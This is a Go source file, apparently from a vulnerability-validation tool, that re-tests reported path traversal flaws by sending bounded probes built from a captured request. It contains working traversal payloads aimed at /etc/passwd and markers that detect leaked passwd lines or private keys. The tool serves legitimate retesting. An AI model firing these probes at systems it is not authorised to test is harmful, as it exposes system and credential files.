package validators

import (
	"bytes"
	"context"
	"fmt"
	"net/url"
	"strings"
	"time"
)

// Pinned probe budget: same rules as the SQLi class (Task 3).
const (
	travProbeCap     = 6
	travProbeTimeout = 3 * time.Second
	travTotalBudget  = 20 * time.Second
)

// Traversal markers: two variants that replace the last path segment plus one
// query-string candidate (servers that LFI off a ?page= style parameter see the
// same ../ chain in the decoded query value). The segment markers are already
// percent-encoded; the query one is decoded because url.Values.Encode adds the
// single encoding layer itself.
const (
	travSegEncoded = "..%2f..%2f..%2fetc%2fpasswd"
	travSegDots    = "....//....//....//etc/passwd"
	travQueryValue = "../../../etc/passwd"
)

// travMarkers are the proof signatures of served secret content: the first
// line of /etc/passwd and private key material.
var travMarkers = []string{"root:", "PRIVATE KEY"}

// ValidateTraversal confirms or refutes a reported path traversal on one
// captured request. Pinned semantics (onda 2.4):
//
//   - CleanReplay first; unstable baseline -> inconclusive (probes skipped).
//   - Probes: both segment markers replace the LAST path segment, then the
//     first sorted query param is set to ../../../etc/passwd. At most 3 probes.
//   - confirmed when a secret-content marker appears in a probe response and
//     not in the baseline (attribution by baseline diff).
//   - marker-free responses across all probes -> refuted; a URL with no path
//     segment and no query candidate -> inconclusive (nothing to probe).
//
// Documented limitation: targets that normalize %2f before matching serve the
// file only under specific decoders — no marker means "not proven from this
// request shape", which stays a retester risk decision.
func ValidateTraversal(ctx context.Context, c Client, snap Snapshot) ProbeResult {
	res := ProbeResult{Class: "traversal", Outcome: Inconclusive}
	start := time.Now()

	stable, ev := CleanReplay(ctx, c, snap)
	res.Stable = stable
	res.Evidence = append(res.Evidence, ev...)
	if !stable {
		res.Evidence = append(res.Evidence, "probes skipped: unstable baseline")
		return res
	}

	baseReq, err := requestFromSnapshot(ctx, snap)
	if err != nil {
		res.Evidence = append(res.Evidence, "baseline error: "+err.Error())
		return res
	}
	baseline, err := c.Do(ctx, baseReq)
	if err != nil {
		res.Evidence = append(res.Evidence, "baseline request error: "+err.Error())
		return res
	}
	baseHasMarker := hasTravMarker(baseline.Body)

	probes := buildTravProbes(snap)
	if len(probes) == 0 {
		res.Evidence = append(res.Evidence, "nothing to probe (no path segment, no query candidate)")
		return res
	}

	for _, p := range probes {
		if time.Since(start) >= travTotalBudget {
			res.Evidence = append(res.Evidence, "probe budget exhausted")
			return res
		}
		pctx, cancel := context.WithTimeout(ctx, travProbeTimeout)
		req, err := requestFromSnapshot(pctx, p.snap)
		var cap *Capture
		if err == nil {
			cap, err = c.Do(pctx, req)
		}
		cancel()
		if err != nil {
			res.Evidence = append(res.Evidence, fmt.Sprintf("probe %s: %v", p.label, err))
			return res // transport failure -> inconclusive
		}
		if m, found := travMarkerLine(cap.Body); found && !baseHasMarker {
			res.Outcome = Confirmed
			res.Evidence = append(res.Evidence, fmt.Sprintf("probe %s served secret content: %s", p.label, m))
			return res
		}
	}
	res.Outcome = Refuted
	res.Evidence = append(res.Evidence, fmt.Sprintf("no secret content across %d probes", len(probes)))
	return res
}

func buildTravProbes(snap Snapshot) []sqliProbe {
	u, err := url.Parse(snap.URL)
	if err != nil {
		return nil
	}
	dir, lastSeg := splitLastSegment(u.Path)

	var out []sqliProbe
	// The marker REPLACES the last segment ("doc..%2f.." would only resolve when
	// a "doc.." directory exists). The raw path keeps the literal %2f bytes:
	// assigning u.Path would re-escape %.
	if lastSeg != "" {
		out = append(out,
			sqliProbe{label: "path=" + travSegEncoded, snap: travSnap(snap, u, dir+travSegEncoded)},
			sqliProbe{label: "path=" + travSegDots, snap: travSnap(snap, u, dir+travSegDots)},
		)
	}
	query := u.Query()
	if n := firstField(sortedKeys(query), nil); n != "" {
		q := cloneValues(query)
		q.Set(n, travQueryValue)
		out = append(out, sqliProbe{
			label: "query:" + n + "=" + travQueryValue,
			snap:  travSnap(snap, u, u.Path), // query carried via nu below
		})
		out[len(out)-1].snap.URL = rawURLString(u, q)
	}
	if len(out) > travProbeCap {
		out = out[:travProbeCap]
	}
	return out
}

// travSnap rebuilds the snapshot with a raw (already percent-encoded) path and
// the original query values.
func travSnap(snap Snapshot, u *url.URL, pathWithSuffix string) Snapshot {
	q := cloneValues(u.Query())
	return Snapshot{
		Method:  snap.Method,
		URL:     rawURLStringWithPath(u, pathWithSuffix, q),
		Headers: snap.Headers,
		Body:    snap.Body,
	}
}

// rawURLStringWithPath renders scheme://[user@]host + rawPath + ?query without
// re-encoding the path (the suffix already carries literal %2f bytes).
func rawURLStringWithPath(u *url.URL, rawPath string, q url.Values) string {
	var b strings.Builder
	b.WriteString(u.Scheme)
	b.WriteString("://")
	if u.User != nil {
		b.WriteString(u.User.String())
		b.WriteString("@")
	}
	b.WriteString(u.Host)
	b.WriteString(rawPath)
	if enc := q.Encode(); enc != "" {
		b.WriteString("?")
		b.WriteString(enc)
	}
	return b.String()
}

// rawURLString renders the same way but derives the raw path from u.Path.
func rawURLString(u *url.URL, q url.Values) string {
	return rawURLStringWithPath(u, u.Path, q)
}

// splitLastSegment splits "/files/doc" into ("/files/", "doc"); a root or empty
// path yields ("", "").
func splitLastSegment(path string) (dir, last string) {
	trimmed := strings.Trim(path, "/")
	if trimmed == "" {
		return "", ""
	}
	i := strings.LastIndex(trimmed, "/")
	if i < 0 {
		return "/", trimmed
	}
	return "/" + trimmed[:i+1], trimmed[i+1:]
}

func hasTravMarker(body []byte) bool {
	for _, m := range travMarkers {
		if bytes.Contains(body, []byte(m)) {
			return true
		}
	}
	return false
}

// travMarkerLine reports the first marker occurrence truncated to one embeddable
// line (at most 48 chars).
func travMarkerLine(body []byte) (string, bool) {
	for _, m := range travMarkers {
		at := bytes.Index(body, []byte(m))
		if at < 0 {
			continue
		}
		end := at + len(m)
		lineEnd := bytes.IndexByte(body[end:], '\n')
		if lineEnd < 0 {
			lineEnd = len(body) - end
		}
		note := strings.TrimSpace(string(body[at : end+lineEnd]))
		if len(note) > 48 {
			note = note[:48]
		}
		return note, true
	}
	return "", false
}
